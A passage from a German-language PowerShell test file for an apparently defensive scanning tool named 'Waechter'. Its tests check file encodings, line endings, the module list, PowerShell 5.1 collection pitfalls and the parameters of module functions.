            if ($treffer) { $stellen.Add(('{0}:{1}: {2}' -f [System.IO.Path]::GetFileName($datei), $a.Extent.StartLineNumber, $a.Extent.Text)) }
        }
    }
    if ($stellen.Count -gt 0) {
        Microsoft.PowerShell.Utility\Write-Host ('       [HINWEIS] ' + $stellen.Count + ' Textvergleich(e) ohne StringComparison (kulturabhaengig) - bitte pruefen:') -ForegroundColor Yellow
        foreach ($s in ($stellen | Select-Object -First 25)) { Microsoft.PowerShell.Utility\Write-Host ('         ' + $s) -ForegroundColor Yellow }
    }
}

Register-WaechterTest -Gruppe 'Qualitaet' -Name 'Alle .ps1 als UTF-8 mit BOM, keine typografischen Zeichen, .cmd ASCII' -Skript {
    $wurzel = Get-WaechterPfad -Art Basis
    $erg = Get-WaechterDateien -Wurzeln @($wurzel) -Erweiterungen @('.ps1', '.psm1', '.psd1', '.cmd') -OrdnerAuslassen @('fixtures', 'Quarantaene', 'Berichte') -OhneAusschluesse
    Assert-WaechterWahr ($erg.Dateien.Count -ge 9) ('Engine-Dateien gefunden: ' + $erg.Dateien.Count)
    $typo = @(0x2018, 0x2019, 0x201A, 0x201C, 0x201D, 0x201E, 0x2013, 0x2014)
    foreach ($f in $erg.Dateien) {
        $bytes = [System.IO.File]::ReadAllBytes($f.FullName)
        if ($f.Extension -eq '.cmd') {
            foreach ($by in $bytes) { if ($by -gt 127) { throw ('Nicht-ASCII in ' + $f.FullName) } }
            continue
        }
        Assert-WaechterWahr ($bytes.Length -ge 3 -and $bytes[0] -eq 0xEF -and $bytes[1] -eq 0xBB -and $bytes[2] -eq 0xBF) ('BOM fehlt (tools\Fix-Encoding.ps1 ausfuehren): ' + $f.FullName)
        $text = [System.Text.Encoding]::UTF8.GetString($bytes)
        foreach ($cp in $typo) { if ($text.IndexOf([char]$cp) -ge 0) { throw ('Typografisches Zeichen U+{0:X4} in {1}' -f $cp, $f.FullName) } }
        $t = $null; $e = $null
        [void][System.Management.Automation.Language.Parser]::ParseFile($f.FullName, [ref]$t, [ref]$e)
        if ($e.Count -gt 0) { throw ('Syntaxfehler in ' + $f.Name + ' Zeile ' + $e[0].Extent.StartLineNumber + ': ' + $e[0].Message) }
    }
}

Register-WaechterTest -Gruppe 'Qualitaet' -Name 'lib\*.ps1 nur ASCII (ausser BOM), Gegenprobe mit Umlaut' -Skript {
    $pruefe = {
        param([byte[]]$b)
        $start = 0
        if ($b.Length -ge 3 -and $b[0] -eq 0xEF -and $b[1] -eq 0xBB -and $b[2] -eq 0xBF) { $start = 3 }
        for ($i = $start; $i -lt $b.Length; $i++) { if ($b[$i] -gt 127) { return $i } }
        return -1
    }
    $lib = [System.IO.Path]::Combine((Get-WaechterPfad -Art Basis), 'lib')
    $dateien = [System.IO.Directory]::GetFiles($lib, '*.ps1')
    Assert-WaechterWahr ($dateien.Length -ge 3) ('lib-Dateien gefunden: ' + $dateien.Length)
    foreach ($f in $dateien) {
        $pos = & $pruefe ([System.IO.File]::ReadAllBytes($f))
        Assert-WaechterGleich (-1) $pos ('Nicht-ASCII (Umlaute als ae/oe/ue schreiben) in ' + $f + ' bei Byte ' + $pos)
    }
    Assert-WaechterWahr ((& $pruefe ([System.Text.Encoding]::UTF8.GetBytes('# M' + [char]0x00FC + 'he'))) -ge 0) 'Gegenprobe: Umlaut erkannt'
    Assert-WaechterGleich (-1) (& $pruefe ([byte[]]@(0xEF, 0xBB, 0xBF, 0x23, 0x20, 0x61))) 'Gegenprobe: BOM allein erlaubt'
}

Register-WaechterTest -Gruppe 'Qualitaet' -Name 'Start-Waechter.cmd: CRLF-Zeilenenden (cmd.exe)' -Skript {
    $cmd = Join-Path (Get-WaechterPfad -Art Basis) 'Start-Waechter.cmd'
    $bytes = [System.IO.File]::ReadAllBytes($cmd)
    for ($i = 0; $i -lt $bytes.Length; $i++) {
        if ($bytes[$i] -eq 10 -and ($i -eq 0 -or $bytes[$i - 1] -ne 13)) { throw ('LF ohne CR in Start-Waechter.cmd an Byte ' + $i + ' (Datei als CRLF speichern)') }
    }
}

Register-WaechterTest -Gruppe 'Qualitaet' -Name 'Feste Modulliste und eigene Dateien' -Skript {
    Assert-WaechterGleichExakt 'Persistenz|System|Projekte|Bibliotheken|QuarantaeneBericht|Bericht' ($script:WaechterModulDateien -join '|') 'Modulliste'
    $basis = Get-WaechterPfad -Art Basis
    foreach ($m in $script:WaechterModulDateien) {
        Assert-WaechterWahr ([System.IO.File]::Exists((Join-Path $basis ('modules\' + $m + '.ps1')))) ('Moduldatei fehlt: ' + $m)
        Assert-WaechterEnthaelt $script:WaechterEigeneEngineDateien ('modules\' + $m + '.ps1') 'Moduldatei in der Liste der eigenen Dateien'
    }
    foreach ($datei in [System.IO.Directory]::GetFiles((Join-Path $basis 'modules'), '*.ps1')) {
        Assert-WaechterWahr ($script:WaechterModulDateien -contains [System.IO.Path]::GetFileNameWithoutExtension($datei)) ('Datei in modules\ steht nicht in der festen Modulliste (wird nicht geladen): ' + $datei)
    }
    foreach ($rel in @('Waechter.ps1', 'Start-Waechter.cmd', 'lib\Common.ps1')) {
        Assert-WaechterEnthaelt $script:WaechterEigeneEngineDateien $rel 'eigene Datei'
    }
    $basis = $basis.TrimEnd([char]'\')
    $liste = [System.Collections.Generic.HashSet[string]]::new([string[]]$script:WaechterEigeneEngineDateien, [System.StringComparer]::OrdinalIgnoreCase)
    $ohneOrdner = [System.Collections.Generic.HashSet[string]]::new([string[]]@('tests', 'Berichte', 'Quarantaene', 'fixtures'), [System.StringComparer]::OrdinalIgnoreCase)
    $ohneDatei = New-WaechterRegex -Muster '(?:\.md|\.bak|~|\.tmp|\.orig)$|^(?:\.git.*|thumbs\.db|desktop\.ini)$'
    $fehlt = [System.Collections.Generic.List[string]]::new()
    $gesehen = 0
    $offen = [System.Collections.Generic.Queue[string]]::new()
    $offen.Enqueue($basis)
    while ($offen.Count -gt 0) {
        $ordner = $offen.Dequeue()
        $rel = ''
        if ($ordner.Length -gt $basis.Length) { $rel = $ordner.Substring($basis.Length + 1) + '\' }
        foreach ($datei in [System.IO.Directory]::GetFiles($ordner)) {
            $name = [System.IO.Path]::GetFileName($datei)
            if ($ohneDatei.IsMatch($name)) { continue }
            $gesehen++
            if (-not $liste.Contains($rel + $name)) { $fehlt.Add($rel + $name) }
        }
        foreach ($unter in [System.IO.Directory]::GetDirectories($ordner)) {
            $uName = [System.IO.Path]::GetFileName($unter)
            if ($ohneOrdner.Contains($uName) -or $uName.StartsWith('.git', [System.StringComparison]::OrdinalIgnoreCase)) { continue }
            $offen.Enqueue($unter)
        }
    }
    Assert-WaechterWahr ($gesehen -ge 10) ('Engine-Dateien gefunden: ' + $gesehen)
    Assert-WaechterGleich 0 $fehlt.Count ('Dateien der Engine fehlen in $script:WaechterEigeneEngineDateien (lib\Common.ps1): ' + ($fehlt -join ', '))
    foreach ($rel in @('lib\Schutz.ps1', 'lib\Nativ.ps1', 'tools\Fix-Encoding.ps1')) {
        if ([System.IO.File]::Exists([System.IO.Path]::Combine($basis, $rel))) { Assert-WaechterEnthaelt $script:WaechterEigeneEngineDateien $rel 'eigene Datei' }
    }
}

Register-WaechterTest -Gruppe 'Qualitaet' -Name 'PS 5.1: kein @($x)/[object[]]$x auf per New-Object erzeugte Generic-Collections' -Skript {
    $wurzel = Get-WaechterPfad -Art Basis
    $erg = Get-WaechterDateien -Wurzeln @($wurzel) -Erweiterungen @('.ps1', '.psm1') -OrdnerAuslassen @('fixtures', 'Quarantaene', 'Berichte') -OhneAusschluesse
    Assert-WaechterWahr ($erg.Dateien.Count -ge 9) ('Engine-Dateien gefunden: ' + $erg.Dateien.Count)
    $schluessel = {
        param($a)
        while ($null -ne $a) {
            if ($a -is [System.Management.Automation.Language.PipelineAst]) {
                if ($a.PipelineElements.Count -ne 1) { return $null }
                $a = $a.PipelineElements[0]; continue
            }
            if ($a -is [System.Management.Automation.Language.CommandExpressionAst]) { $a = $a.Expression; continue }
            if ($a -is [System.Management.Automation.Language.ParenExpressionAst]) { $a = $a.Pipeline; continue }
            break
        }
        if ($a -is [System.Management.Automation.Language.VariableExpressionAst]) { return ('$' + $a.VariablePath.UserPath).ToLowerInvariant() }
        if ($a -is [System.Management.Automation.Language.MemberExpressionAst] -or $a -is [System.Management.Automation.Language.IndexExpressionAst]) {
            return ($a.Extent.Text -replace '\s', '').ToLowerInvariant()
        }
        return $null
    }
    $istNewObjectGeneric = {
        param($s)
        while ($null -ne $s) {
            if ($s -is [System.Management.Automation.Language.PipelineAst]) {
                if ($s.PipelineElements.Count -ne 1) { return $false }
                $s = $s.PipelineElements[0]; continue
            }
            if ($s -is [System.Management.Automation.Language.CommandExpressionAst]) { $s = $s.Expression; continue }
            if ($s -is [System.Management.Automation.Language.ParenExpressionAst]) { $s = $s.Pipeline; continue }
            break
        }
        if ($s -isnot [System.Management.Automation.Language.CommandAst]) { return $false }
        if ([string]$s.GetCommandName() -ne 'New-Object') { return $false }
        $typ = $null
        $elemente = $s.CommandElements
        for ($i = 1; $i -lt $elemente.Count; $i++) {
            $el = $elemente[$i]
            if ($el -is [System.Management.Automation.Language.CommandParameterAst]) {
                if ('TypeName'.StartsWith($el.ParameterName, [System.StringComparison]::OrdinalIgnoreCase)) {
                    if ($null -ne $el.Argument) { $typ = $el.Argument } elseif ($i + 1 -lt $elemente.Count) { $typ = $elemente[$i + 1] }
                    break
                }
                if ($null -eq $el.Argument -and $el.ParameterName -notmatch '^(?i)Strict$') { $i++ }
                continue
            }
            $typ = $el
            break
        }
        if ($null -eq $typ) { return $false }
        $text = $typ.Extent.Text
        if ($typ -is [System.Management.Automation.Language.StringConstantExpressionAst]) { $text = $typ.Value }
        return (($text -replace '^[''"\s]+', '') -match '^(?i)(?:System\.)?Collections\.Generic\.')
    }
    $bereich = {
        param($n)
        $p = $n.Parent
        while ($null -ne $p -and $p -isnot [System.Management.Automation.Language.ScriptBlockAst]) { $p = $p.Parent }
        return $p
    }
    $liegtIn = {
        param($vorfahr, $n)
        $p = $n
        while ($null -ne $p) { if ([object]::ReferenceEquals($p, $vorfahr)) { return $true }; $p = $p.Parent }
        return $false
    }
    $pruefe = {
        param($ast, [string]$DateiName)
        $aus = [System.Collections.Generic.List[string]]::new()
        $zugewiesen = @{}
        foreach ($z in $ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.AssignmentStatementAst] }, $true)) {
            if (-not (& $istNewObjectGeneric $z.Right)) { continue }
            $k = & $schluessel $z.Left
            if ($null -eq $k) { continue }
            if (-not $zugewiesen.ContainsKey($k)) { $zugewiesen[$k] = [System.Collections.Generic.List[object]]::new() }
            $zugewiesen[$k].Add([pscustomobject]@{ Zeile = $z.Extent.StartLineNumber; Bereich = (& $bereich $z) })
        }
        if ($zugewiesen.Count -eq 0) { return , $aus.ToArray() }
        $kandidaten = $ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.ArrayExpressionAst] -or $n -is [System.Management.Automation.Language.ConvertExpressionAst] }, $true)
        foreach ($n in $kandidaten) {
            $innen = $null
            if ($n -is [System.Management.Automation.Language.ArrayExpressionAst]) {
                if ($n.SubExpression.Statements.Count -ne 1) { continue }
                $innen = $n.SubExpression.Statements[0]
            } else {
                if ([string]$n.Type.TypeName.FullName -notmatch '^(?i)(?:System\.)?Object\[\]$') { continue }
                if ($n.Parent -is [System.Management.Automation.Language.AssignmentStatementAst] -and [object]::ReferenceEquals($n.Parent.Left, $n)) { continue }
                $innen = $n.Child
            }
            $k = & $schluessel $innen
            if ($null -eq $k -or -not $zugewiesen.ContainsKey($k)) { continue }
            $dateiweit = ($k.StartsWith('$script:') -or $k.StartsWith('$global:'))
            foreach ($eintrag in $zugewiesen[$k]) {
                if ($dateiweit -or (& $liegtIn $eintrag.Bereich $n)) {
                    $aus.Add(('{0}:{1} {2} (New-Object in Zeile {3})' -f $DateiName, $n.Extent.StartLineNumber, $n.Extent.Text, $eintrag.Zeile))
                    break
                }
            }
        }
        return , $aus.ToArray()
    }
    $t = $null; $e = $null
    $beispiel = @(
        '$l = New-Object System.Collections.Generic.List[object]'
        '$a = @($l)'
        '$b = [object[]]$l'
        '$c = @($l | Sort-Object)'
        '$d = $l.ToArray()'
        '$h = @{}; $h.L = New-Object ''System.Collections.Generic.List[object]'''
        '$x = @($h.L)'
        '$n = [System.Collections.Generic.List[object]]::new(); $y = @($n)'
        'function F { $q = New-Object System.Collections.Generic.List[object]; return , $q }'
        'function G { $z = @($q) }'
        'function H { $w = New-Object System.Collections.Generic.List[object]; 1 | ForEach-Object { $u = @($w) } }'
        'function I { $script:s = New-Object System.Collections.Generic.List[object] }'
        'function J { $v = @($script:s) }'
    ) -join "`n"
    $probe = & $pruefe ([System.Management.Automation.Language.Parser]::ParseInput($beispiel, [ref]$t, [ref]$e)) 'Beispiel'
    $zeilen = @($probe | ForEach-Object { [int](($_ -split ' ')[0].Split(':')[1]) }) -join ','
    Assert-WaechterGleich '2,3,7,11,13' $zeilen ('Gegenprobe: ' + (@($probe) -join ' | '))
    $meldungen = [System.Collections.Generic.List[string]]::new()
    foreach ($f in $erg.Dateien) {
        $t = $null; $e = $null
        $ast = [System.Management.Automation.Language.Parser]::ParseFile($f.FullName, [ref]$t, [ref]$e)
        if ($e.Count -gt 0) { continue }
        foreach ($m in (& $pruefe $ast ($f.FullName.Substring($wurzel.Length).TrimStart('\')))) { $meldungen.Add($m) }
    }
    if ($meldungen.Count -gt 0) {
        throw ($meldungen.Count.ToString() + ' Stelle(n) mit @()/[object[]] auf per New-Object erzeugter Generic-Collection (PS 5.1: "Argument types do not match"; Abhilfe ::new(), .ToArray() oder foreach): ' + ($meldungen.ToArray() -join ' | '))
    }
}

Register-WaechterTest -Gruppe 'Qualitaet' -Name 'Module: Einstiegsfunktionen mit exakten Parametern' -Skript {
    $erwartet = [ordered]@{
        'Invoke-WaechterPersistenz'               = @('Kontext')
        'Invoke-WaechterSystem'                   = @('Kontext')
        'Get-WaechterDefenderStatus'              = @('Kontext')
        'Invoke-WaechterProjekte'                 = @('Kontext')
        'Get-WaechterProjektBereinigungVorschau'  = @('Fund', 'Kontext')
        'Invoke-WaechterProjektBereinigung'       = @('Fund', 'Kontext', 'Bestaetigt')
        'New-WaechterBericht'                     = @('Funde', 'Kontext', 'Module', 'DauerMs', 'JsonPfad', 'HtmlPfad')
        'Get-WaechterVorschau'                    = @('Fund', 'Kontext')
        'Invoke-WaechterAktion'                   = @('Fund', 'Kontext')
        'Get-WaechterQuarantaeneListe'            = @('Kontext', 'Alle')
        'Invoke-WaechterWiederherstellung'        = @('Kontext', 'QuarantaeneId')
        'Invoke-WaechterQuarantaene'              = @('Kontext', 'Funde')
    }
    foreach ($fn in $erwartet.Keys) {
        $cmd = Get-Command -Name $fn -CommandType Function -ErrorAction SilentlyContinue
        Assert-WaechterWahr ($null -ne $cmd) ('Funktion fehlt: ' + $fn)
        foreach ($p in $erwartet[$fn]) { Assert-WaechterWahr ($cmd.Parameters.ContainsKey($p)) ($fn + ' ohne Parameter -' + $p) }
    }
    $k = New-WaechterKontext -Modus Status -KeineFragen
    $d = Get-WaechterDefenderStatus -Kontext $k
    foreach ($s in @('echtzeit', 'verhalten', 'manipulationsschutz', 'cloud', 'pua', 'probenUebermittlung', 'signaturVersion', 'signaturAlterTage', 'letzterSchnellscan', 'letzterVollscan', 'aktiveBedrohungen')) {
        Assert-WaechterWahr ($d.Contains($s)) ('Defender-Status ohne Schluessel ' + $s)
    }
}
